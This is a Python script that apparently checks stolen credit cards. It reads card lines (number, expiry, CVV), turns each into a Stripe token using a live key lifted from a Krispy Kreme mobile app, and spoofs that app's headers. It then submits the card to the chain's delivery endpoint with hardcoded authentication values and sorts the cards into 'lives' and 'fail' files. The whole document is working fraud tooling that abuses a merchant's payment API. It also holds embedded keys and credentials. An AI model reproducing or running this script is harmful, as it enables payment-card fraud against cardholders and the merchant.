#!/usr/bin/env python3
from datetime import datetime
import json
import os
import sys
import requests

if getattr(sys, "frozen", False):
    BASE_DIR = os.path.dirname(sys.executable)
else:
    BASE_DIR = os.path.dirname(__file__)

DATA_DIR = os.path.join(BASE_DIR, "data") if os.path.exists(os.path.join(BASE_DIR, "data")) else BASE_DIR
os.makedirs(DATA_DIR, exist_ok=True)

LIVES_FILE = os.path.join(DATA_DIR, "lives.txt")
FAIL_FILE = os.path.join(DATA_DIR, "fail.txt")

COSTO_SUCCESS = 4.0
COSTO_FAIL = 0.0


def procesar_tarjeta_api(correo, password, linea_cc):
    try:
        cc_partes = linea_cc.split("|")
        cc = cc_partes[0]
        mm = cc_partes[1]
        yyyy = cc_partes[2]
        ccv = cc_partes[3]
    except IndexError:
        return False, "Formato incorrecto en la línea de tarjeta"

    ultimos_4 = cc[-4:]
    timestamp_str = datetime.now().strftime("%Y-%m-%dT%H:%M:%S")

    signature = "536d78c71f0010d53a48beb0d6935c47"
    credential_pwd = (
        "JN84D5Gvhn946voUKVivpiPKZKjpvK0qPSVo/A285gNDM+OuHRnV/+"
        "HyiRIQGmy67lleTpPG7M35VJe15FLrZA=="
    )

    session = requests.Session()

    stripe_url = "https://api.stripe.com/v1/tokens"
    stripe_headers = {
        "Host": "api.stripe.com",
        "Content-Type": "application/x-www-form-urlencoded",
        "Accept-Encoding": "gzip, deflate, br",
        "Stripe-Version": "2020-08-27",
        "User-Agent": "KrispyKreme/1 CFNetwork/3826.500.111.2.2 Darwin/24.4.0",
        "Connection": "keep-alive",
        "Accept": "*/*",
        "Accept-Language": "es-MX,es-419;q=0.9,es;q=0.8",
        "X-Stripe-User-Agent": '{"type":"iPad11,6","os_version":"18.4","bindings_version":"24.14.0","vendor_identifier":"3B576E16-E88C-4CBC-A3A0-E0490F33025C","lang":"objective-c","model":"iPad"}',
        "Authorization": "Bearer pk_live_51OjVj8FXiwuOsp7TTDvOZMPwEf81Jf8vmLt0pj9Mip3RcjHQIMyV4FIV9UKdIKY9WBY0GiFd1Oo2NY4Dpd0L3VrR00XBj375RZ",
    }
    stripe_payload = f"card[cvc]={ccv}&card[exp_month]={mm}&card[exp_year]={yyyy}&card[name]=Juan%20Perez&card[number]={cc}&payment_user_agent=stripe-ios/24.14.0%3B%20variant.payments-ui%3B%20STPPaymentCardTextField"

    try:
        resp_stripe = session.post(stripe_url, headers=stripe_headers, data=stripe_payload, timeout=15)
        stripe_json = resp_stripe.json()
        card_token_id = stripe_json.get("id")
        if not card_token_id:
            error_msg = stripe_json.get("error", {}).get("message", "Error al generar token en Stripe")
            return False, error_msg
    except Exception as e:
        return False, f"Excepción en Stripe: {e}"

    krispy_url = "https://krispykreme.adomicil.io/Payment/Card/Add"
    krispy_payload = {
        "Data": {
            "Card": {
                "CardIsCredit": True,
                "CardNoExt": "",
                "CardStreet": "",
                "CardExpirationYear": yyyy,
                "DeviceId": card_token_id,
                "CardLast4": ultimos_4,
                "CardExpirationMonth": mm,
                "CardPhone": "2481709250",
                "CardNoInt": "",
                "CardZipCode": "",
                "CardEmail": correo,
                "CardNeighborhood": "",
                "CardToken": card_token_id,
                "CardMunicipality": "",
                "CardBankName": "Jpmorgan Chase Bank N.A.",
                "CardBrand": "visa",
                "CardHolderName": "Juan Perez",
                "Cardcvv": ccv,
            }
        },
        "Auth": {
            "CredentialPlatform": "mail",
            "Signature": signature,
            "CredentialData": correo,
            "CredentialPwd": credential_pwd,
            "Timestamp": timestamp_str,
            "CredentialLogin": correo,
        },
    }
    krispy_headers = {
        "Host": "krispykreme.adomicil.io",
        "Content-Type": "application/json; charset=UTF-8",
        "x-language": "es",
        "Connection": "keep-alive",
        "Accept": "*/*",
        "Accept-Language": "es-MX,es-419;q=0.9,es;q=0.8",
        "User-Agent": "KrispyKreme/1 CFNetwork/3826.500.111.2.2 Darwin/24.4.0",
    }

    try:
        resp_krispy = session.post(
            krispy_url,
            headers=krispy_headers,
            data=json.dumps(krispy_payload),
            timeout=15,
        )
        krispy_json = resp_krispy.json()
        response_data = krispy_json.get("Response", {})
        return_code = response_data.get("ReturnCode", 500)
        return_message = response_data.get("ReturnMessage", "Desconocido")

        if return_code == 200 or "exito" in return_message.lower():
            with open(LIVES_FILE, "a", encoding="utf-8") as f:
                f.write(f"{linea_cc} | {return_message}\n")
            return True, return_message
        else:
            with open(FAIL_FILE, "a", encoding="utf-8") as f:
                f.write(f"{linea_cc} | {return_message}\n")
            return False, return_message

    except Exception as e:
        err_msg = f"Error en Krispy Kreme: {e}"
        with open(FAIL_FILE, "a", encoding="utf-8") as f:
            f.write(f"{linea_cc} | {err_msg}\n")
        return False, err_msg
